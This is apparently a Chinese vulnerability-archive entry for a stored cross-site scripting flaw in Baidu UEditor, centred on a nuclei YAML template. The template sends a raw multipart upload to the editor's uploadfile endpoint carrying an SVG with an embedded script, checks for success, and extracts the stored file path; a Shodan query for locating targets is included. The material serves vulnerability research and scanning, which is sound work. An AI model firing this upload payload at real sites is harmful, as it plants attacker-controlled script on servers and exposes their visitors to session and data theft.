---
title: 'ueditor-xss: ueditor - Cross Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: baidu
product: ueditor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ueditor/ueditor-xss.yaml
biupoc_url: https://poc.biu.life/ti/8Bsqk6muDxYFJ7e9znq0JD9zGjy6AERCXu8VWW-5zm9bUggcfXfoGa3ISQUe-qHFzXSII11nfLJSBPS7ef8
references:
- https://s4e.io/tools/ueditor-cross-site-scripting
- https://vulmon.com/searchpage?q=ueditor
- https://github.com/BaizeSec/bylibrary/blob/main/docs/%E6%BC%8F%E6%B4%9E%E5%BA%93/02-%E7%BC%96%E8%BE%91%E5%99%A8%E6%BC%8F%E6%B4%9E/Ueditor/Ueditor%20%E5%AD%98%E5%82%A8xss%E6%BC%8F%E6%B4%9E.md
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/02-%E7%BC%96%E8%BE%91%E5%99%A8%E6%BC%8F%E6%B4%9E/Ueditor/Ueditor%20%E5%8F%8D%E5%B0%84xss%E6%BC%8F%E6%B4%9E/
- https://www.sentinelone.com/vulnerability-database/cve-2026-4186/
- https://nvd.nist.gov/vuln/detail/CVE-2026-3027
- https://github.com/zyx0814/dzzoffice/issues/244
- https://vuldb.com/submit/380092
- https://www.vicarius.io/vsociety/products/18424_75015/ueditor
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.4.0
---

# ueditor-xss: ueditor - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8Bsqk6muDxYFJ7e9znq0JD9zGjy6AERCXu8VWW-5zm9bUggcfXfoGa3ISQUe-qHFzXSII11nfLJSBPS7ef8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ueditor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The latest vulnerability version of UEditor, a rich text web editor, allows for XML file uploads which can lead to stored cross-site scripting (XSS) attacks.

## PoC

```yaml
id: ueditor-xss

info:
  name: ueditor - Cross Site Scripting
  author: pwnhxl
  severity: high
  description: |
    The latest vulnerability version of UEditor, a rich text web editor, allows for XML file uploads which can lead to stored cross-site scripting (XSS) attacks.
  reference:
    - https://blog.csdn.net/weixin_50464560/article/details/124803185
    - https://github.com/fex-team/ueditor/releases/tag/v1.4.3.3
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"ueditor"
  tags: ueditor,xss,intrusive,vuln
variables:
  randstring: "{{to_lower(rand_base(16))}}"

http:
  - raw:
      - |
        POST /ueditor/php/controller.php?action=uploadfile HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{randstring}}

        ------WebKitFormBoundary{{randstring}}
        Content-Disposition: form-data; name="upfile"; filename="test.xml"
        Content-Type: application/vnd.ms-excel

        <?xml version="1.0" standalone="no"?>
        <!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
        <svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">
           <rect width="300" height="100" style="fill:rgb(0,0,255);stroke-width:3;stroke:rgb(0,0,0)" />
           <script type="text/javascript">
              alert(document.domain);
           </script>
        </svg>
        ------WebKitFormBoundary{{randstring}}--

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'state":"SUCCESS'
          - '.xml","title'
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: file_path
        part: body
        group: 1
        regex:
          - 'url":"(.*)","title'
# digest: 4a0a004730450220015e4a358143ada4d0a2278f14daf8311ee63be2e7ea6420b8921aa209e09942022100ba1ffc96fe7f2740a94d234b0c19c4b1e07c1460be1e5f18cdb4f1e6fd91e104:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ueditor-xss-ueditor-cross-site-scripting.yaml`](../../pocs/2025/2025_ueditor-xss-ueditor-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ueditor/ueditor-xss.yaml
- https://s4e.io/tools/ueditor-cross-site-scripting
- https://vulmon.com/searchpage?q=ueditor
- https://github.com/BaizeSec/bylibrary/blob/main/docs/%E6%BC%8F%E6%B4%9E%E5%BA%93/02-%E7%BC%96%E8%BE%91%E5%99%A8%E6%BC%8F%E6%B4%9E/Ueditor/Ueditor%20%E5%AD%98%E5%82%A8xss%E6%BC%8F%E6%B4%9E.md
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/02-%E7%BC%96%E8%BE%91%E5%99%A8%E6%BC%8F%E6%B4%9E/Ueditor/Ueditor%20%E5%8F%8D%E5%B0%84xss%E6%BC%8F%E6%B4%9E/
- https://www.sentinelone.com/vulnerability-database/cve-2026-4186/
- https://nvd.nist.gov/vuln/detail/CVE-2026-3027
- https://github.com/zyx0814/dzzoffice/issues/244
- https://vuldb.com/submit/380092
- https://www.vicarius.io/vsociety/products/18424_75015/ueditor
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.4.0
